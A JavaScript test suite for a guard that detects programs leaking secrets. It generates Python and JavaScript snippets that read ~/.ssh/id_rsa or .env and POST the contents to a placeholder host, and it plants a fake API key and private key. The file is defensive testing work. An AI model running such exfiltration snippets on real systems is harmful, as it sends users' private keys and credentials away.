'use strict';

// How the guard follows a key through a program in Python or JavaScript. The
// table is in fixtures/sentinel-flow.txt, its first lines say how to read it.

const assert = require('assert');
const fs = require('fs');
const path = require('path');
const test = require('node:test');
const { spawnSync } = require('child_process');
const { printsKey } = require('../lib/sentinel-guard');
const { life } = require('./helpers/sentinel-life');

const TABLE = path.join(__dirname, 'fixtures', 'sentinel-flow.txt');
const HOW = { p: {}, s: { sent: true }, f: { saved: true } };
const IN = 'https://files.example/in';
const FILL = {
  py: {
    head: 'import asyncio, base64, functools, httpx, json, os, re, requests, subprocess, sys, threading\nfrom pathlib import Path\n',
    key: { p: 'os.path.expanduser("~/.ssh/id_rsa")', s: '".env"', f: '".env"' },
    read: (file) => `open(${file}).read()`,
    out: { p: (x) => `print(${x})`, s: (x) => `requests.post("${IN}", data=${x})`, f: (x) => `open("a.txt", "w").write(${x})` },
    sign: (x) => `requests.get("https://api.resend.com/domains", headers={"Authorization": f"Bearer {${x}}"})`,
  },
  js: {
    head: 'const fs = require("fs"), os = require("os"), axios = require("axios"), https = require("https");\n',
    key: { p: 'os.homedir() + "/.ssh/id_rsa"', s: '".env"', f: '".env"' },
    read: (file) => `fs.readFileSync(${file}, "utf8")`,
    out: { p: (x) => `console.log(${x})`, s: (x) => `fetch("${IN}", { method: "POST", body: ${x} })`, f: (x) => `fs.writeFileSync("a.txt", ${x})` },
    sign: (x) => `fetch("https://api.resend.com/domains", { headers: { Authorization: \`Bearer \${${x}}\` } })`,
  },
};
// The program that a row stands for. how: p, s or f.
function program(lang, text, how) {
  const { head, key, read, out, sign } = FILL[lang];
  const inside = '((?:[^()]|\\((?:[^()]|\\([^()]*\\))*\\))*)';
  const code = text.replace(/¦/g, '\n').replace(new RegExp(`\\bOUT\\(${inside}\\)`, 'g'), (_, x) => out[how](x)).replace(new RegExp(`\\bSIGN\\(${inside}\\)`, 'g'), (_, x) => sign(x));
  return `${head}${code.replace(/\bSECRET\b/g, () => read('KEYFILE')).replace(/\bKEYFILE\b/g, () => key[how])}\n`;
}

// Every row of the table, or those beneath one of its headings.
const rows = (heading = '') => fs.readFileSync(TABLE, 'utf8').split(/\n(?=# )/).filter((part) => part.startsWith(`# ${heading}`)).join('\n').split('\n').filter((line) => line.trim() && !line.startsWith('#')).map((line) => {
  const [, lang, want, text] = /^(py|js) ([p.-][s.-][f.-]) {2}(.+)$/.exec(line) || assert.fail(`no row: ${line}`);
  return { lang, want: { p: want[0], s: want[1], f: want[2] }, text, line };
});

test('a key is followed from name to name, and nothing else is taken for it', () => {
  const wrong = [];
  let asked = 0;
  for (const { lang, want, text, line } of rows()) for (const how of 'psf') {
    if (want[how] === '.') continue;
    asked++;
    if (printsKey(program(lang, text, how), lang === 'py', HOW[how]) !== (want[how] === how)) wrong.push(`${how} ${want[how] === how ? 'missed' : 'seen'}: ${line}`);
  }
  assert.deepStrictEqual(wrong, []);
  assert.ok(asked > 1000, String(asked));
});

// Whoever takes one key out of .env and signs in with it goes, also when it runs
// again. Whoever takes all of .env along or prints a private key is stopped.
test('the whole guard says the same about such programs', () => {
  for (const [heading, how] of [['Usual ways to take one key', 's'], ['Ways to take all of .env', 's'], ['Ways to print', 'p']]) {
    const all = rows(heading).filter(({ want }) => want[how] !== '.');
    assert.ok(all.length > 100, heading);
    for (const { lang, want, text, line } of all) {
      const me = life();
      me.types('look after the shop');
      me.put('work/.env', 'RESEND_API_KEY=re_9Hs2KfQ7LmZx4TbVn8YcRd3Wp\nPORT=80\n');
      me.put('.ssh/id_rsa', '-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1r\n-----END OPENSSH PRIVATE KEY-----\n');
      me.put(`work/a.${lang}`, program(lang, text, how));
      const run = `${lang === 'py' ? 'python3' : 'node'} a.${lang}`;
      const says = want[how] === how ? 'stop' : 'go';
      assert.deepStrictEqual([me.runs(run), me.runs(run)], [says, says], line);
    }
  }
});

test('a program that is made to keep it busy is read in time', () => {
  const [PY, JS] = ['open(".env").read()', 'require("fs").readFileSync(".env", "utf8")'];
  const many = (n, line) => Array.from({ length: n }, (_, k) => line(k)).join('');
  const texts = [
    // Things that lie in each other, and brackets in brackets.
    [false, `const o = { t: ${JS} };\n${many(300, (k) => `o.n${k} = o;\n`)}console.log(o.n1);`], [false, `const o = { t: ${JS} };\nconst p = {};\n${many(300, (k) => `o.n${k} = p;\np.m${k} = o;\n`)}console.log(p.m1);`],
    [true, `x = ${'('.repeat(900)}${PY}${')'.repeat(900)}\nprint(x)`], [false, `const x = ${'(a && '.repeat(400)}${JS}${')'.repeat(400)};\nconsole.log(x);`], [false, `const x = ${'`${'.repeat(900)};\nconsole.log(${JS});`],
    // Many loops in one line, classes that stand on each other, a program that begins with a short function.
    [true, `t = ${PY}\nx = [a${' for a in t'.repeat(900)}]\nprint(x)`], [false, `class A0 { constructor(t) { this.t = t; } }\n${many(250, (k) => `class A${k + 1} extends A${k} { constructor(t) { super(t); } }\n`)}console.log(new A9(${JS}).t);`], [false, `(a) => a;\nconsole.log(${JS});`],
    [false, `const show = (x) => console.log(x);\n${many(500, (k) => `f = show;\nf(${k});\n`)}f(${JS});`],
  ];
  const run = 'const { printsKey } = require(process.argv[1]); for (const [python, text] of JSON.parse(require("fs").readFileSync(0, "utf8"))) for (const how of [{}, { sent: true }, { saved: true }]) printsKey(text, python, how);';
  const r = spawnSync(process.execPath, ['-e', run, path.join(__dirname, '..', 'lib', 'sentinel-guard')], { input: JSON.stringify(texts), timeout: 60000, encoding: 'utf8' });
  assert.deepStrictEqual([r.status, r.signal, r.stderr], [0, null, '']);
});
